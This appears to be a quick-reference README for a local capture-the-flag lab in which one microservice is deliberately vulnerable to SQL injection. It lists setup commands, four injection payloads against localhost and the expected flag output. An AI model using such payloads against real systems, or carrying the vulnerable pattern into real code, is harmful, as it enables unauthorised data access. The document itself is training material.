# CTF Microservices - Quick Reference

## 🚀 Quick Start

### Option 1: Docker (Recommended)
```bash
cd ctf-microservices
docker-compose up -d
# Access: http://localhost:8080
```

### Option 2: Manual (Development)
```bash
# Terminal 1: App1
cd app1
npm install
npm start

# Terminal 2: App2
cd app2
npm install
npm start

# Terminal 3: Frontend
cd frontend
npm install
npx http-server index.html --port 3000

# Terminal 4: Nginx (manual or using nginx locally)
```

## 🔓 SQL Injection Payloads

### Payload 1: Boolean-based
```
http://localhost:8080/api/app2/note?id=1 OR 1=1
```

### Payload 2: UNION-based
```
http://localhost:8080/api/app2/note?id=999 UNION SELECT id, title, content, author, created_at FROM notes--
```

### Payload 3: String-based
```
http://localhost:8080/api/app2/note?id=1' OR '1'='1
```

### Payload 4: Extract specific content
```
http://localhost:8080/api/app2/note?id=1 UNION SELECT 1,2,3,4,5--
http://localhost:8080/api/app2/note?id=1 UNION SELECT id,'TITLE',content,'AUTHOR','2024'--
```

## 📊 Expected Output

When successfully exploiting the vulnerability:

```json
[
  {
    "id": 999,
    "title": "Admin Secret",
    "content": "FLAG{SQLi_Is_Dangerous_Use_Prepared_Statements!}",
    "author": "admin"
  }
]
```

## 📱 Frontend Features

- **Left Panel**: Test App1 (Safe service)
  - Load User: Get single user data
  - List All: See all users
  
- **Right Panel**: Test App2 (Vulnerable service)
  - Load Note: Extract note data using SQLi
  - Hints for attack payloads

## 🛠️ Service Details

| Service | Port | Status | Security |
|---------|------|--------|----------|
| Nginx | 8080 | Frontend Proxy | ✅ |
| App1 | 3001 | User Profiles | ✅ Safe |
| App2 | 3002 | Notes | ⚠️ SQLi Vulnerable |

## 🔧 Troubleshooting

### Services not starting
```bash
docker-compose down -v
docker-compose build --no-cache
docker-compose up -d
```

### Clear databases
```bash
docker-compose down -v
docker-compose up -d
```

### View logs
```bash
docker-compose logs -f
docker-compose logs -f app1
docker-compose logs -f app2
docker-compose logs -f nginx
```

## 📝 Database Inspection

### Connect to App1 DB
```bash
sqlite3 app1/app1.db
> SELECT * FROM users;
```

### Connect to App2 DB
```bash
sqlite3 app2/app2.db
> SELECT * FROM notes;
```

## 🎯 Challenge Progression

1. ✅ Load frontend (http://localhost:8080)
2. ✅ Test App1 (safe) - learn API
3. ✅ Test simple App2 queries (id=1, id=2)
4. ⚠️ Try SQL injection payloads
5. 🎉 Find the FLAG!
6. 📚 Study the differences in code

---

For detailed documentation, see `README.md`
